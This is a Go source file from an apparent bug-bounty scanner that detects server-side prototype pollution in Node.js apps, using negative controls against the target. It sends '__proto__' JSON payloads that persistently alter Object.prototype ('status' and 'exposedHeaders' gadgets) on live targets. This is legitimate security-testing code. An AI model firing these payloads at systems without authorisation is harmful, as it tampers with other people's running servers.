// Package protopollution detects server-side (Node.js) prototype
// pollution -- an attacker-controlled write onto Object.prototype
// itself (via an unsafe recursive merge of request-body/query-string
// input, the overwhelmingly common real-world cause: a hand-rolled
// deep-merge, or a vulnerable version of lodash.merge/deepmerge/qs
// processing something like `{"__proto__": {"x": "y"}}` and walking
// into the real prototype instead of a plain object property) --
// generically, without any CVE-specific or app-specific knowledge of
// what gadget might consume the polluted property downstream.
//
// This is deep, real research, not a guess: this package implements
// the black-box detection methodology Gareth Heyes/PortSwigger
// published ("Server-side prototype pollution: Black box detection
// without the pain", 2023, github.com/portswigger/
// server-side-prototype-pollution) -- confirmed independently via
// WebFetch against that research before writing a single payload here,
// per this project's standing "research the real technique before
// shipping a new detection pattern" rule.
//
// THE CORE INSIGHT THAT MAKES THIS SAFE AND GENERIC: Object.prototype
// pollution, once it happens, persists for the life of the target's
// Node process and is read by EVERY object that doesn't have its own
// same-named property -- including ones belonging to totally unrelated
// framework internals (Express, the cors package, http-errors) that
// have nothing to do with the endpoint that was actually vulnerable.
// Pollute one well-known, framework-internal property with a value
// chosen to be completely harmless functionally but to flip one
// specific, narrow, independently-observable detail of a LATER HTTP
// response -- if that detail changes exactly as predicted, and does
// NOT change when the identical payload is sent with the "__proto__"
// key deliberately mangled (the negative control, ruling out a parser
// that just happens to misbehave on any unusual nested JSON shape),
// pollution is proven, not guessed.
//
// Gadgets implemented here (both from the pollution table in that same
// published research, chosen specifically because each is reversible/
// non-destructive and never risks breaking the target's own
// functionality -- see each gadget's own doc comment):
//   - status (the http-errors package): changes the HTTP status code
//     of a framework-generated error response.
//   - exposedHeaders (the cors package): adds an attacker-chosen header
//     name to every response's Access-Control-Expose-Headers header.
//
// Deliberately NOT implemented: the OAST/NODE_OPTIONS technique from
// the same research, which the research's own authors warn can cause
// denial-of-service and persists a change to how the ENTIRE Node
// process launches child processes -- out of bounds for this project's
// standing no-destructive-techniques rule, even though it is the most
// powerful variant.
//
// This package deliberately stops at proving the pollution PRIMITIVE
// exists -- it does not attempt to chain it into RCE or data exfiltration
// itself. See internal/attackchain's "cvematch-protopollution-chain"
// rule for how a CONFIRMED finding from this package gets correlated
// against a separately-reported library CVE (e.g. axios's
// CVE-2026-44495, a prototype-pollution GADGET reachable once some
// OTHER vulnerability -- exactly what this package finds -- has
// already polluted the prototype) into a single, honestly-worded
// combined finding, without ever claiming this package proved that
// specific library's gadget was triggered.
package protopollution

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net/http"
	"strings"

	"bbtool/internal/modules/apischema"
	"bbtool/internal/rawreq"
)

const (
	SeverityHigh = "high"
)

// Finding is one observation from this package.
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string
}

// maxEndpointsPerHost bounds how many documented JSON endpoints get a
// pollution attempt per host -- each gadget needs at least 2 real
// requests (pollute + probe, sometimes a third for the control), so
// this is a real cost control, matching every other TestAPIEndpoint-
// style check in this project.
const maxEndpointsPerHost = 6

// randomMarker returns a short random hex string, unique per attempt --
// used both as a distinctive HTTP status code suffix is not needed
// (status codes are small integers, see statusGadget) and as the
// Access-Control-Expose-Headers marker header NAME itself.
func randomMarker() string {
	b := make([]byte, 6)
	_, _ = rand.Read(b)
	return hex.EncodeToString(b)
}

// buildPollutionBody returns baseline (the endpoint's own other
// fields, untouched) plus a top-level "__proto__" key carrying
// gadgetProp/gadgetVal -- when a vulnerable recursive merge walks this
// object into a target object that itself inherits from
// Object.prototype (the standard case: `merge({}, req.body)`),
// JSON.parse has already turned "__proto__" into a perfectly ordinary
// own-property on the parsed object (this is exactly why the technique
// works at all: `"__proto__"` as a literal JSON KEY is NOT the same
// special syntax as `obj.__proto__` in JS source -- JSON.parse builds
// a real, inert "__proto__"-named own property, and only a merge
// function that then does `target[key] = value` for every key,
// INCLUDING "__proto__", walks it onto the real prototype).
func buildPollutionBody(baseline map[string]string, gadgetProp string, gadgetVal any, protoKey string) map[string]any {
	body := map[string]any{}
	for k, v := range baseline {
		body[k] = v
	}
	body[protoKey] = map[string]any{gadgetProp: gadgetVal}
	return body
}

// sendJSON POSTs/PUTs/PATCHes (per method) body as JSON to fullURL,
// returning the response (NOT yet Body-closed -- callers inspect
// status/headers themselves) and the captured raw request.
func sendJSON(ctx context.Context, client *http.Client, fullURL, method string, body any) (*http.Response, string, error) {
	raw, err := json.Marshal(body)
	if err != nil {
		return nil, "", err
	}
	req, err := http.NewRequestWithContext(ctx, method, fullURL, bytes.NewReader(raw))
	if err != nil {
		return nil, "", err
	}
	req.Header.Set("Content-Type", "application/json")
	rawReq := rawreq.Capture(req)
	resp, err := client.Do(req)
	return resp, rawReq, err
}

// sendMalformedJSON POSTs literally invalid JSON with a JSON content
// type -- reliably rejected at the body-parser-middleware level (before
// any route-specific logic ever runs) by Express's express.json()/
// body-parser and equivalents across virtually every real Node.js
// backend, which is exactly why this is a safe, app-shape-independent
// way to deterministically reach http-errors' own error-construction
// code (see statusGadget below) regardless of what the endpoint itself
// actually does.
func sendMalformedJSON(ctx context.Context, client *http.Client, fullURL, method string) (*http.Response, string, error) {
	req, err := http.NewRequestWithContext(ctx, method, fullURL, strings.NewReader(`{"bbtool":`))
	if err != nil {
		return nil, "", err
	}
	req.Header.Set("Content-Type", "application/json")
	rawReq := rawreq.Capture(req)
	resp, err := client.Do(req)
	return resp, rawReq, err
}

// statusGadget targets the http-errors package's own error-status
// lookup: an error object's HTTP status comes from its own "status"
// (or "statusCode") property when present, falling through to
// Object.prototype otherwise for an error raised WITHOUT one set
// explicitly -- which is exactly the generic "malformed JSON body"
// error Express's own body-parser middleware raises. Polluting "status"
// with an otherwise-never-occurring HTTP status code (598 -- not a
// real registered status) and then re-sending the SAME malformed-JSON
// probe: if the response status genuinely CHANGES from the normal
// 400-shaped baseline to exactly 598, that status was never going to
// appear by any other means, proving the polluted value was read.
func statusGadget(ctx context.Context, client *http.Client, fullURL, method string, baseline map[string]string, onAttempt func(string)) *Finding {
	const pollutedStatus = 598

	baselineResp, _, err := sendMalformedJSON(ctx, client, fullURL, method)
	if err != nil {
		return nil
	}
	baselineResp.Body.Close()
	if baselineResp.StatusCode < 400 || baselineResp.StatusCode >= 500 || baselineResp.StatusCode == pollutedStatus {
		// This endpoint doesn't signal "malformed body" with an
		// ordinary 4xx at all (or already happens to answer with our
		// chosen marker status for some unrelated reason) -- no usable
		// baseline to detect a change against, see this file's own doc
		// comment for why that's a hard stop rather than a guess.
		return nil
	}

	// Negative control BEFORE the real attempt, not after: identical
	// shape, but "__proto__" is mangled so it can never reach the real
	// prototype chain. Unlike a stateless check (e.g. nosqli's
	// runOperatorPass, where re-verifying a control AFTER a hit makes
	// sense because a login attempt leaves no lasting state), prototype
	// pollution is explicitly PERSISTENT for the life of the process --
	// running the control after the real attempt would always "confirm"
	// the control too, simply because the real pollution from moments
	// earlier is still sitting there. Running it first, against
	// guaranteed-pristine state, is the only ordering that can actually
	// distinguish "this body shape alone changes something" from "the
	// real prototype was genuinely reached."
	controlResp, _, cerr := sendJSON(ctx, client, fullURL, method, buildPollutionBody(baseline, "status", pollutedStatus, "__proto_x__"))
	if cerr != nil {
		return nil
	}
	controlResp.Body.Close()
	controlProbeResp, _, cerr2 := sendMalformedJSON(ctx, client, fullURL, method)
	if cerr2 != nil {
		return nil
	}
	controlProbeResp.Body.Close()
	if controlProbeResp.StatusCode == pollutedStatus {
		// Something about this body SHAPE alone (not specifically
		// "__proto__" reaching the real prototype) changes the error
		// status -- a flaky endpoint or a WAF/body-size artifact, not
		// real prototype pollution. Stop here rather than guess.
		return nil
	}

	if onAttempt != nil {
		onAttempt("trying prototype-pollution status-gadget (http-errors) at " + fullURL)
	}
	pollResp, pollRaw, perr := sendJSON(ctx, client, fullURL, method, buildPollutionBody(baseline, "status", pollutedStatus, "__proto__"))
	if perr != nil {
		return nil
	}
	pollResp.Body.Close()

	probeResp, probeRaw, perr2 := sendMalformedJSON(ctx, client, fullURL, method)
	if perr2 != nil {
		return nil
	}
	probeResp.Body.Close()
	if probeResp.StatusCode != pollutedStatus {
		return nil
	}

	return &Finding{
		Title:    "Server-side prototype pollution confirmed (http-errors \"status\" gadget)",
		Severity: SeverityHigh, Exploited: true,
		Description: fmt.Sprintf("Submitting a JSON body containing \"__proto__\": {\"status\": %d} to %s (%s), then re-sending a malformed-JSON "+
			"request that normally returns a plain %d error, instead returned HTTP %d -- a status code that cannot occur by any other means. "+
			"A fresh negative control (the identical payload with the \"__proto__\" key deliberately mangled so it can never reach the real "+
			"prototype) did NOT reproduce this, ruling out a flaky endpoint or WAF artifact. This proves a value placed on Object.prototype was "+
			"read by framework-internal error-handling code (the http-errors package's own status lookup) completely unrelated to this endpoint's "+
			"own logic -- the underlying bug is an unsafe recursive merge of request-body input somewhere in this application, not in the code "+
			"that happened to read it back out here. Prototype pollution persists for the life of the Node process once triggered; this value "+
			"(an otherwise-harmless integer never read outside error-status lookups) was chosen specifically to avoid any functional impact.",
			pollutedStatus, fullURL, method, baselineResp.StatusCode, probeResp.StatusCode),
		Evidence:   fmt.Sprintf("malformed-JSON baseline=%d, after pollution=%d, control (mangled key)=%d", baselineResp.StatusCode, probeResp.StatusCode, controlProbeResp.StatusCode),
		URL:        fullURL,
		RawRequest: pollRaw + "\n---probe---\n" + probeRaw,
	}
}

// exposedHeadersGadget targets the cors npm package's own
// exposedHeaders option, read off the request's config object with no
// own-property check in older versions -- Object.prototype.exposedHeaders,
// once polluted, is echoed back verbatim as the
// Access-Control-Expose-Headers response header on EVERY subsequent
// response from that process, regardless of which endpoint is hit. A
// unique, scan-generated marker string used as the polluted value (not
// a real header name) can never legitimately appear there by
// coincidence.
func exposedHeadersGadget(ctx context.Context, client *http.Client, fullURL, method string, baseline map[string]string, onAttempt func(string)) *Finding {
	marker := "bbtool-pp-" + randomMarker()

	baselineResp, _, err := sendCORSProbe(ctx, client, fullURL)
	if err != nil {
		return nil
	}
	baselineExposed := baselineResp.Header.Get("Access-Control-Expose-Headers")
	baselineResp.Body.Close()
	if strings.Contains(baselineExposed, marker) {
		return nil // can't happen (marker is freshly random) but stay defensive
	}

	// Negative control BEFORE the real attempt, not after -- see
	// statusGadget's own doc comment for why: prototype pollution is
	// PERSISTENT, so a control run AFTER a real hit would always
	// "confirm" too, simply because the earlier real pollution is still
	// sitting in shared process state. Running it first, against
	// guaranteed-pristine state, is the only ordering that actually
	// distinguishes "this body shape alone does something" from "the
	// real prototype was genuinely reached."
	controlResp, _, cerr := sendJSON(ctx, client, fullURL, method, buildPollutionBody(baseline, "exposedHeaders", marker, "__proto_x__"))
	if cerr != nil {
		return nil
	}
	controlResp.Body.Close()
	controlProbeResp, _, cerr2 := sendCORSProbe(ctx, client, fullURL)
	if cerr2 != nil {
		return nil
	}
	controlExposed := controlProbeResp.Header.Get("Access-Control-Expose-Headers")
	controlProbeResp.Body.Close()
	if strings.Contains(controlExposed, marker) {
		// Impossible since marker is freshly random and the mangled key
		// can't reach anything -- stay defensive the same way the
		// baseline check above does.
		return nil
	}

	if onAttempt != nil {
		onAttempt("trying prototype-pollution exposedHeaders-gadget (cors) at " + fullURL)
	}
	pollResp, pollRaw, perr := sendJSON(ctx, client, fullURL, method, buildPollutionBody(baseline, "exposedHeaders", marker, "__proto__"))
	if perr != nil {
		return nil
	}
	pollResp.Body.Close()

	probeResp, probeRaw, perr2 := sendCORSProbe(ctx, client, fullURL)
	if perr2 != nil {
		return nil
	}
	probeExposed := probeResp.Header.Get("Access-Control-Expose-Headers")
	probeResp.Body.Close()
	if !strings.Contains(probeExposed, marker) {
		return nil
	}

	return &Finding{
		Title:    "Server-side prototype pollution confirmed (cors \"exposedHeaders\" gadget)",
		Severity: SeverityHigh, Exploited: true,
		Description: fmt.Sprintf("Submitting a JSON body containing \"__proto__\": {\"exposedHeaders\": %q} to %s (%s), then re-requesting the "+
			"page with an Origin header, caused that exact, scan-generated marker string (never a real header name) to appear in the "+
			"Access-Control-Expose-Headers response header -- on a request that never itself mentioned it. A fresh negative control (the "+
			"identical payload with \"__proto__\" deliberately mangled) did NOT reproduce this. This proves a value placed on Object.prototype "+
			"was read by the cors package's own CORS-header-building code, completely unrelated to this endpoint's own logic -- the underlying "+
			"bug is an unsafe recursive merge of request-body input somewhere in this application. Prototype pollution persists for the life "+
			"of the Node process once triggered; this marker is inert and was never used to actually widen any real CORS exposure.",
			marker, fullURL, method),
		Evidence:   fmt.Sprintf("Access-Control-Expose-Headers after pollution: %q (control: %q)", probeExposed, controlExposed),
		URL:        fullURL,
		RawRequest: pollRaw + "\n---probe---\n" + probeRaw,
	}
}

// sendCORSProbe is exposedHeadersGadget's own follow-up request -- a
// plain GET carrying an Origin header, enough to make a real cors-
// package-protected server compute and return its
// Access-Control-Expose-Headers response header.
func sendCORSProbe(ctx context.Context, client *http.Client, fullURL string) (*http.Response, string, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, fullURL, nil)
	if err != nil {
		return nil, "", err
	}
	req.Header.Set("Origin", "https://bbtool-protopollution-probe.invalid")
	rawReq := rawreq.Capture(req)
	resp, err := client.Do(req)
	return resp, rawReq, err
}

// gadgets is every registered detection technique, tried in order,
// stopping at the first one a target confirms per endpoint -- adding a
// future gadget (a new framework-internal property with its own
// independently-observable side effect) is exactly one more entry
// here, nothing else in this package changes.
var gadgets = []func(ctx context.Context, client *http.Client, fullURL, method string, baseline map[string]string, onAttempt func(string)) *Finding{
	statusGadget,
	exposedHeadersGadget,
}

// TestAPIEndpoint tries every registered gadget's pollution-and-probe
// sequence against ep's own documented JSON body, mirroring every
// other TestAPIEndpoint in this project (ssti/ssrf/blindsqli/
// reflectedxss/nosqli/openredirect) for how a documented endpoint is
// resolved and its baseline fields are filled in.
func TestAPIEndpoint(ctx context.Context, client *http.Client, baseURL string, ep apischema.Endpoint, onAttempt func(string)) []Finding {
	fullURL, err := apischema.ResolveURL(baseURL, ep)
	if err != nil {
		return nil
	}
	method := strings.ToUpper(strings.TrimSpace(ep.Method))
	if method == "" {
		method = http.MethodPost
	}
	if method == http.MethodGet {
		// A GET request has no JSON body to pollute through.
		return nil
	}
	_, _, _, baseline := apischema.BaselineParams(ep)

	var out []Finding
	for _, g := range gadgets {
		if ctx.Err() != nil {
			return out
		}
		if f := g(ctx, client, fullURL, method, baseline, onAttempt); f != nil {
			out = append(out, *f)
			// One confirmed primitive is enough evidence for this
			// endpoint -- every gadget proves the exact same underlying
			// bug (an unsafe recursive merge somewhere in this app), so
			// trying the rest would only add noise, not new signal.
			break
		}
	}
	return out
}
